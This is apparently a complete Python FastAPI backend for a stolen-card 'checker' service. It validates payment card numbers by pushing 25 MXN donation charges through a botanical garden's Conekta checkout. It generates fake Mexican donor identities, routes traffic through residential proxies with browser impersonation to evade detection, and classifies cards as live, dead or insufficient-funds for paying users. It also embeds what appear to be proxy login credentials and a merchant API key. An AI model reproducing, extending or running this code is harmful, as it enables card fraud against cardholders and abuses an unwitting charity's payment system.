# backend.py - API sincronizada con lattice.js (v3)
# Envuelve check_single del checker botanicoculiacan (Conekta v1)
# Charged FIJO 25 MXN. Fondos insuficientes se etiqueta en apiConekta.
# Endpoints: GET /api/health  |  POST /api/check-card

import asyncio
import base64
import json
import os
import random
import re
import threading
import time
from datetime import datetime
from typing import Optional, Tuple
import jwt  # PyJWT
import requests as rq
from curl_cffi import requests as curl_requests

from fastapi import FastAPI, Header, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from pydantic import BaseModel, Field

import warnings
warnings.filterwarnings("ignore")

# ============================================================================
# CONFIGURACIÓN
# ============================================================================

PROXY_URL = os.getenv(
    "PROXY_URL",
    "http://smart-cbj3govbr0f8_area-MX:IWjDjM6hMRg6PCRj@proxy.smartproxy.net:3120"
)

BASE = "https://botanicoculiacan.org"
DONAR_URL = BASE + "/donar"
TARJETA_URL = BASE + "/donarTarjeta/{monto}"
PAY_URL = BASE + "/pay.php"
TOKEN_URL = "https://api.conekta.io/tokens"

PUBLIC_KEY = os.getenv("CONEKTA_PUBLIC_KEY", "key_S8CFGKE1szKz8czViNpocsg")
AUTH_HEADER = "Basic " + base64.b64encode((PUBLIC_KEY + ":").encode()).decode()

MONTO = "25"                       # CHARGED FIJO — el cliente NO lo puede cambiar
DESCRIPTION = "Pesos mexicanos"
IMPERSONATE = "chrome"

API_TOKEN = os.getenv("API_TOKEN", "cyberterroristas-secret-token")
REQUIRE_AUTH = os.getenv("REQUIRE_AUTH", "1") == "1"

MAX_RETRIES = 8
MAX_CONCURRENT = int(os.getenv("MAX_CONCURRENT", "4"))

TOKEN_HEADERS = {
    "accept": "application/vnd.conekta-v0.3.0+json",
    "content-type": "application/json",
    "conekta-client-user-agent": '{"agent":"Conekta JavascriptBindings-AJAX/v2.0.0 build 2.1.2"}',
    "x-tokenization-source": "conekta.js",
}
PAY_HEADERS = {
    "referer": DONAR_URL,
    "x-requested-with": "XMLHttpRequest",
}

# ============================================================================
# DATOS RANDOMIZADOS DEL DONANTE
# ============================================================================

NOMBRES = ["Juan", "Maria", "Jose", "Guadalupe", "Jesus", "Alejandro", "Fernanda",
           "Rosa", "Carlos", "Ana", "Miguel", "Diana", "Luis", "Sofia", "Jorge",
           "Veronica", "Pedro", "Carmen", "Ricardo", "Laura", "Andres", "Patricia",
           "Manuel", "Teresa", "Francisco", "Isabel", "David", "Gloria", "Hector", "Angela"]
APELLIDOS = ["Perez Lopez", "Hernandez Garcia", "Martinez Rodriguez", "Sanchez Ramirez",
             "Gonzalez Flores", "Torres Cruz", "Ramirez Morales", "Flores Gutierrez",
             "Reyes Reyes", "Jimenez Vazquez", "Castillo Alvarez", "Ortiz Moreno",
             "Ruiz Diaz", "Aguilar Chavez", "Mendoza Castillo", "Roman Herrera",
             "Silva Dominguez", "Chavez Ruiz", "Cortes Navarro", "Molina Vega",
             "Delgado Ramos", "Navarro Ortega", "Guerrero Campos", "Pacheco Soto"]


def random_buyer() -> dict:
    nombre = random.choice(NOMBRES).strip()
    apellidos = random.choice(APELLIDOS)
    primer = apellidos.split()[0]
    telefono = "".join(random.choice("23456789") for _ in range(1)) + \
               "".join(random.choice("0123456789") for _ in range(9))
    correo = f"{nombre.lower().replace(' ', '')}.{primer.lower()}{random.randint(10, 999)}@{random.choice(['gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com'])}"
    titular = f"{nombre} {apellidos}".upper()
    return {"nombre": nombre, "apellidos": apellidos, "telefono": telefono,
            "correo": correo, "titular": titular}


# ============================================================================
# LÓGICA DE NEGOCIO (Conekta v1)
# ============================================================================

def build_session() -> curl_requests.Session:
    s = curl_requests.Session(impersonate=IMPERSONATE)
    s.proxies = {"http": PROXY_URL, "https": PROXY_URL}
    return s


def open_pages(session: curl_requests.Session) -> None:
    r1 = session.get(DONAR_URL, timeout=45)
    if r1.status_code != 200:
        raise RuntimeError(f"donar HTTP {r1.status_code}")
    r2 = session.get(TARJETA_URL.format(monto=MONTO), timeout=60)
    if r2.status_code != 200:
        raise RuntimeError(f"donarTarjeta HTTP {r2.status_code}")


def tokenize(number: str, mm: str, yy: str, cvv: str, titular: str) -> Tuple[Optional[str], str]:
    body = {"card": {"name": titular, "number": number, "cvc": cvv,
                     "exp_month": mm, "exp_year": yy}}
    r = rq.post(TOKEN_URL, json=body,
                headers={"authorization": AUTH_HEADER, **TOKEN_HEADERS},
                proxies={"http": PROXY_URL, "https": PROXY_URL}, timeout=45)
    try:
        j = r.json()
    except Exception:
        raise RuntimeError(f"tokens HTTP {r.status_code}: {r.text[:80]}")
    if j.get("id"):
        return j["id"], ""
    code = j.get("code") or j.get("type") or "?"
    msg = j.get("message_to_purchaser") or j.get("message") or "token unknown"
    return None, f"{code}: {msg}"


def pay(session: curl_requests.Session, buyer: dict, tok: str, number: str) -> Tuple[bool, str]:
    card_hyphenated = "-".join(number[i:i + 4] for i in range(0, len(number), 4))
    payload = {
        "conektaTokenId": tok,
        "name": f"{buyer['nombre']} {buyer['apellidos']}",
        "email": buyer["correo"],
        "description": DESCRIPTION,
        "total": MONTO,
        "card": card_hyphenated,
    }
    r = session.post(PAY_URL, data=payload, headers=PAY_HEADERS, timeout=60)
    if r.status_code != 200:
        raise RuntimeError(f"pay HTTP {r.status_code}: {r.text[:120]}")
    text = r.text.strip()
    return text == "1", text


def _is_insufficient_funds(msg: str) -> bool:
    """Detecta decline por fondos insuficientes en el texto de pay.php."""
    if not msg:
        return False
    low = msg.lower()
    return any(k in low for k in (
        "fondos insuficientes", "insufficient funds", "insufficient_funds",
        "saldo insuficiente", "no funds", "not enough funds"
    ))


def check_flow(number: str, mm: str, yy: str, cvv: str) -> Tuple[str, str, bool]:
    """Devuelve (status, message, insufficient_funds)."""
    s = build_session()
    buyer = random_buyer()
    open_pages(s)
    tok, tok_err = tokenize(number, mm, yy, cvv, buyer["titular"])
    if not tok:
        return "DEATH", tok_err, False
    ok, msg = pay(s, buyer, tok, number)
    if ok:
        return "LIVE", "aprobada por Conekta", False
    return "DEATH", msg or "declinada", _is_insufficient_funds(msg)


# ============================================================================
# PARSING / VALIDACIÓN
# ============================================================================

def _luhn_ok(number: str) -> bool:
    total, alt = 0, False
    for ch in reversed(number):
        d = ord(ch) - 48
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        total += d
        alt = not alt
    return total % 10 == 0


def parse_card_line(line: str, now_year: int, now_month: int) -> Tuple[Optional[tuple], str]:
    parts = None
    for sep in ("|", ",", ";", "\t", " "):
        test = line.split(sep)
        if len(test) == 4:
            parts = [p.strip() for p in test]
            break
    if not parts:
        return None, "Formato invalido (se espera numero|MM|AAAA|CVV)"
    card_number, exp_month, exp_year_raw, cvv = parts
    if not card_number.isdigit() or len(card_number) < 15 or not _luhn_ok(card_number):
        return None, "Tarjeta invalida (Luhn)"
    if not exp_month.isdigit() or not 1 <= int(exp_month) <= 12:
        return None, "Mes invalido"
    if not cvv.isdigit() or len(cvv) < 3:
        return None, "CVV invalido"
    if len(exp_year_raw) == 4:
        exp_year = int(exp_year_raw)
    elif len(exp_year_raw) == 2:
        exp_year = 2000 + int(exp_year_raw)
    else:
        return None, "Formato de ano invalido"
    if exp_year < now_year or (exp_year == now_year and int(exp_month) < now_month):
        return None, "Tarjeta expirada"
    return (card_number, exp_month.zfill(2), exp_year, cvv), ""


def mask_card(cc_line: str) -> str:
    parts = cc_line.strip().split("|")
    if len(parts) < 4:
        return cc_line.strip()
    num = re.sub(r"\D", "", parts[0])
    masked = (num[:4] + "*" * max(0, len(num) - 8) + num[-4:]) if len(num) >= 8 else "*" * len(num)
    return f"{masked}|**|**|***"


# ============================================================================
# CHECK SINGLE (con retry + detección de fondos insuficientes)
# ============================================================================

def check_single(cc_line: str) -> dict:
    t0 = time.perf_counter()
    now = datetime.now()
    card, parse_error = parse_card_line(cc_line.strip(), now.year, now.month)

    insufficient_funds = False
    if card is None:
        status, message = "DEATH", parse_error or "Invalid card"
    else:
        card_number, exp_month, exp_year, cvv = card
        yy = f"{exp_year % 100:02d}"
        status, message = "ERROR", "Unknown"
        for attempt in range(1, MAX_RETRIES + 1):
            try:
                status, message, insufficient_funds = check_flow(card_number, exp_month, yy, cvv)
            except Exception as e:
                status, message = "ERROR", f"{type(e).__name__}: {e}"
                insufficient_funds = False
            if status in ("LIVE", "DEATH"):
                break
            if attempt < MAX_RETRIES:
                wait = min(90.0, 6.0 + attempt * 5.0) + random.uniform(0, 6)
                time.sleep(wait)

    if status == "LIVE":
        api_resp = "Approved 25MXN 🟢"
    elif status == "DEATH":
        if insufficient_funds:
            api_resp = "Declined 25MXN 🔴 (fondos insuficientes)"
        else:
            api_resp = "Declined 25MXN 🔴"
    else:
        api_resp = "Error ⚠️"

    return {
        "card": mask_card(cc_line),
        "response": message,
        "apiConekta": api_resp,
        "timeTaken": f"{time.perf_counter() - t0:.2f}s",
        "insufficient_funds": insufficient_funds,
    }


# ============================================================================
# FASTAPI
# ============================================================================

app = FastAPI(title="Lattice Checker API", version="3.0.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=[
        "https://astralchk.com",
        "https://www.astralchk.com",
        # añade aquí cualquier otro dominio que use el gate
    ],
    allow_credentials=True,
    allow_methods=["GET", "POST", "OPTIONS"],
    allow_headers=["Authorization", "Content-Type", "X-Device-Fingerprint"],
    expose_headers=["*"],
    max_age=600,
)

_sem = threading.Semaphore(MAX_CONCURRENT)
_lock = threading.Lock()
_request_count = 0


class CheckCardRequest(BaseModel):
    card: str = Field(..., min_length=12, description="numero|MM|AAAA|CVV")
    amount: Optional[str] = Field(
        None,
        description="IGNORADO. El backend usa MONTO='25' fijo. Solo se acepta por compatibilidad."
    )




JWT_SECRET = os.getenv("JWT_SECRET", "")           # ⚠️ MISMO secreto que usa tu login
JWT_ALGORITHM = os.getenv("JWT_ALGORITHM", "HS256")
JWT_AUDIENCE = os.getenv("JWT_AUDIENCE", None)     # opcional
JWT_ISSUER = os.getenv("JWT_ISSUER", None)         # opcional


def _verify_auth(authorization: Optional[str], fingerprint: Optional[str]) -> None:
    if not REQUIRE_AUTH:
        return
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(status_code=401, detail="Falta Authorization Bearer")
    token = authorization.split(" ", 1)[1].strip()

    if not JWT_SECRET:
        # Sin secreto configurado: fallback a comparación estática (solo dev)
        if token != API_TOKEN:
            raise HTTPException(status_code=401, detail="Token inválido")
    else:
        try:
            payload = jwt.decode(
                token,
                JWT_SECRET,
                algorithms=[JWT_ALGORITHM],
                audience=JWT_AUDIENCE,
                issuer=JWT_ISSUER,
                options={"verify_aud": bool(JWT_AUDIENCE), "verify_iss": bool(JWT_ISSUER)},
            )
        except jwt.ExpiredSignatureError:
            raise HTTPException(status_code=401, detail="Token expirado")
        except jwt.InvalidTokenError as e:
            raise HTTPException(status_code=401, detail=f"Token inválido: {e}")

        # Validación opcional: fingerprint embebido en el JWT
        fp_in_token = payload.get("fingerprint") or payload.get("device_fingerprint")
        if fp_in_token and fingerprint and fp_in_token != fingerprint:
            raise HTTPException(status_code=401, detail="Fingerprint no coincide con el token")

    if not fingerprint:
        raise HTTPException(status_code=400, detail="Falta X-Device-Fingerprint")

def _to_front_contract(original: dict, elapsed: float) -> dict:
    """
    Contrato plano para el front (analizarRespuestaAPI):
      { success, status, message, apiConekta, timeTaken, raw }
    - status ∈ LIVE | DEAD | 3DS | ERROR
    - message: string plano (puede contener "fondos insuficientes")
    - apiConekta: señal principal
    - raw: objeto original de check_single para trazabilidad
    """
    api = (original.get("apiConekta") or "").lower()
    msg = original.get("response") or ""
    insufficient = bool(original.get("insufficient_funds"))

    if "approved" in api or "🟢" in api:
        status = "LIVE"
    elif "declined" in api or "🔴" in api:
        status = "DEAD"
    else:
        status = "ERROR"

    if "requires_action" in msg.lower() or "3d secure" in msg.lower() or "3ds" in msg.lower():
        status = "3DS"

    return {
        "success": True,
        "status": status,
        "message": msg,                 # string plano (NO objeto)
        "apiConekta": original.get("apiConekta"),
        "timeTaken": original.get("timeTaken"),
        "insufficient_funds": insufficient,
        "raw": original,
        "elapsed": round(elapsed, 2),
    }


@app.get("/api/health")
async def health(
    authorization: Optional[str] = Header(None),
    x_device_fingerprint: Optional[str] = Header(None, alias="X-Device-Fingerprint"),
):
    try:
        _verify_auth(authorization, x_device_fingerprint)
    except HTTPException as e:
        return JSONResponse(status_code=e.status_code, content={"status": "error", "detail": e.detail})

    return {
        "status": "ok",
        "service": "lattice-checker",
        "version": "3.0.0",
        "charged_fixed_mxn": MONTO,
        "proxy_configured": bool(PROXY_URL),
        "max_concurrent": MAX_CONCURRENT,
        "requests_served": _request_count,
        "timestamp": datetime.utcnow().isoformat() + "Z",
    }


@app.post("/api/check-card")
async def check_card(
    body: CheckCardRequest,
    request: Request,
    authorization: Optional[str] = Header(None),
    x_device_fingerprint: Optional[str] = Header(None, alias="X-Device-Fingerprint"),
):
    global _request_count

    try:
        _verify_auth(authorization, x_device_fingerprint)
    except HTTPException as e:
        return JSONResponse(status_code=e.status_code,
                            content={"success": False, "status": "ERROR", "message": e.detail})

    card_line = body.card.strip()
    if not card_line:
        raise HTTPException(status_code=400, detail="card vacío")

    # CHARGED FIJO: ignoramos cualquier amount del cliente. Solo log si difiere.
    if body.amount and str(body.amount).strip() != MONTO:
        print(f"[warn] cliente envió amount={body.amount!r}, ignorado (MONTO fijo={MONTO})")

    t0 = time.perf_counter()

    acquired = _sem.acquire(timeout=300)
    if not acquired:
        return JSONResponse(
            status_code=503,
            content={"success": False, "status": "ERROR", "message": "Servidor ocupado (semáforo)"},
        )

    try:
        with _lock:
            _request_count += 1
        loop = asyncio.get_event_loop()
        original = await loop.run_in_executor(None, check_single, card_line)
    except Exception as e:
        original = {
            "card": mask_card(card_line),
            "response": f"{type(e).__name__}: {e}",
            "apiConekta": "Error ⚠️",
            "timeTaken": f"{time.perf_counter() - t0:.2f}s",
            "insufficient_funds": False,
        }
    finally:
        _sem.release()

    elapsed = time.perf_counter() - t0
    return _to_front_contract(original, elapsed)


@app.exception_handler(Exception)
async def generic_handler(request: Request, exc: Exception):
    return JSONResponse(
        status_code=500,
        content={"success": False, "status": "ERROR", "message": f"{type(exc).__name__}: {exc}"},
    )


if __name__ == "__main__":
    import uvicorn
    port = int(os.getenv("PORT", "8000"))
    uvicorn.run(app, host="0.0.0.0", port=port, log_level="info")